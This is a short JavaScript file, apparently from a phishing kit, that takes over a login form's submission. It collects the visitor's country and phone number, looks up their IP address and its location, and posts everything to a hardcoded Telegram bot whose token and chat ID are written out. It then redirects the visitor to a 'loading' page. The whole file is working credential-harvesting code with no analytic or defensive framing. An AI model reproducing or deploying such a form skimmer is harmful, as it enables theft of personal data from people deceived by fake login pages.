document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault();

    const botToken = '7960683453:AAEixpve5fwgqfQQZB4tpwojNSCBeA5Whhc';
    const chatId = '8436854369';
    const country = document.querySelector('select[name="country"]').value;
    const tlef = document.querySelector('input[name="tlef"]').value;
    const ipResponse = await fetch('https://api.ipify.org?format=json');
    const ipData = await ipResponse.json();
    const userIp = ipData.ip;
    const countryResponse = await fetch('https://ipinfo.io/' + userIp + '/country?token=09537162b78e60');
    const userCountry = await countryResponse.text();
    const message = 'País: ' + country + '\nTeléfono: ' + tlef + '\nIP: ' + userIp + '\nPaís: ' + userCountry;
    const telegramUrl = 'https://api.telegram.org/bot' + botToken + '/sendMessage';
    try {
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message
            })
        });

        if (response.ok) {
            window.location.href = 'loading.html';
        } else {
            alert('Error al enviar la información.');
        }
    } catch (error) {
        console.error('Error:', error);
        alert('Ocurrió un error al intentar enviar la información.');
    }
});